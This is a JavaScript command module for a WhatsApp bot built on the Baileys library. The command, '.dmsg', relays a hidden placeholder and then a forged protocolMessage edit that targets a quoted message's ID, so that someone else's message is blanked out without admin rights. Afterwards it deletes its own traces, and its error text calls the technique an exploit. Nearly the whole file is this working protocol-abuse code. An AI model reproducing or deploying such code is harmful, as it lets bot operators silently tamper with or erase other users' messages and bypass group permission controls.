// src/commands/owner/dmsg.js
// Command: .dmsg (reply to a message)
// Description: Attempts to delete someone else's message without admin privileges using protocolMessage.
// Permission: Owner or higher

import { delay } from 'baileys'; // Adjust to '@whiskeysockets/baileys' if needed
import config from '../../config/config.js';
import { child } from '../../core/logger.js';
import { box } from '../../utils/formatter.js';

const log = child('dmsg');
const P = config.bot.prefix;
const CMD = `${P}dmsg`;
const panel = (title, lines) => box(title, lines);

// ============================================================
// Helpers
// ============================================================
function getChatJid(message) {
    return (
        message?.key?.remoteJid ||
        message?.chat ||
        message?.from ||
        message?.jid ||
        message?.msg?.key?.remoteJid ||
        null
    );
}

function extractMessageId(relayResult) {
    if (!relayResult) return null;
    if (typeof relayResult === 'string') return relayResult;
    if (typeof relayResult === 'object') {
        return relayResult?.key?.id || relayResult?.id || relayResult?.message?.key?.id || null;
    }
    return null;
}

async function safeReply(sock, message, chatJid, text) {
    try {
        if (typeof message?.reply === 'function') return await message.reply(text);
        if (chatJid) return await sock.sendMessage(chatJid, { text }, { quoted: message });
    } catch (err) {
        log.error({ err: err.message }, 'safeReply failed');
    }
}

// ============================================================
// Command Definition
// ============================================================
export default {
    name: 'dmsg',
    aliases: ['deletemsg', 'ghostdel'],
    category: 'owner',
    description: 'Attempts to delete someone else\'s message without admin privileges via protocolMessage.',
    usage: '(reply)',
    permission: 'owner',
    enabled: true,
    cooldown: 0,

    async execute(sock, message, args, ctx) {
        const chatJid = getChatJid(message);
        if (!chatJid) return;

        // 1) Permission guard
        if (ctx?.access && !ctx.access.isOwner && !ctx.access.isCreator && !ctx.access.isRoot) {
            return safeReply(sock, message, chatJid, panel('DMSG', ['Access denied.', 'Owner rank required.']));
        }

        // 2) Ensure command is used as a reply
        const quotedId = 
            message?.quoted?.key?.id || 
            message?.quoted?.id || 
            message?.message?.extendedTextMessage?.contextInfo?.stanzaId;

        if (!quotedId) {
            return safeReply(sock, message, chatJid, panel('DMSG', [
                'Reply to the message you want to delete.',
                `Example: reply to a message with ${CMD}`
            ]));
        }

        // 3) Execution block
        let tempId1 = null;
        let tempId2 = null;

        try {
            // Step A: Send an invisible placeholder message (groupStatusMessageV2)
            const res1 = await sock.relayMessage(
                chatJid,
                {
                    groupStatusMessageV2: {
                        message: {
                            extendedTextMessage: {
                                text: '',
                                contextInfo: {
                                    isGroupStatus: true,
                                },
                            },
                        },
                    },
                },
                {}
            );
            tempId1 = extractMessageId(res1);

            if (!tempId1) {
                throw new Error('Failed to obtain a valid temporary message ID (tempId1).');
            }

            // Step B: Send a protocolMessage (type 14) to edit the target message to a null character
            const res2 = await sock.relayMessage(
                chatJid,
                {
                    protocolMessage: {
                        key: {
                            remoteJid: chatJid, // NEO BOT uses remoteJid instead of jid
                            fromMe: true,
                            id: tempId1,
                        },
                        type: 14,
                        editedMessage: {
                            extendedTextMessage: {
                                text: '\0', // Null character to make it appear empty
                                contextInfo: {
                                    isGroupStatus: false,
                                },
                            },
                        },
                    },
                },
                {
                    messageId: quotedId, // Target the quoted message
                }
            );
            tempId2 = extractMessageId(res2);

            // Step C: Wait a moment for WhatsApp to process
            await delay(100);

            // Step D: Cleanup temporary messages
            const cleanupPromises = [];
            if (tempId1) {
                cleanupPromises.push(
                    sock.sendMessage(chatJid, {
                        delete: {
                            remoteJid: chatJid,
                            id: tempId1,
                            fromMe: true,
                        },
                    })
                );
            }
            if (tempId2) {
                cleanupPromises.push(
                    sock.sendMessage(chatJid, {
                        delete: {
                            remoteJid: chatJid,
                            id: tempId2,
                            fromMe: true,
                        },
                    })
                );
            }

            await Promise.allSettled(cleanupPromises);
            log.warn({ chatJid, quotedId }, 'Attempted message deletion via protocolMessage');

        } catch (err) {
            log.error({ err: err.message, quotedId }, 'dmsg failed');
            return safeReply(
                sock, 
                message, 
                chatJid, 
                panel('DMSG', [
                    `❌ ${err?.message || err}`,
                    'Note: This exploit may be patched or ignored in recent WhatsApp versions.',
                ])
            );
        }
    },
};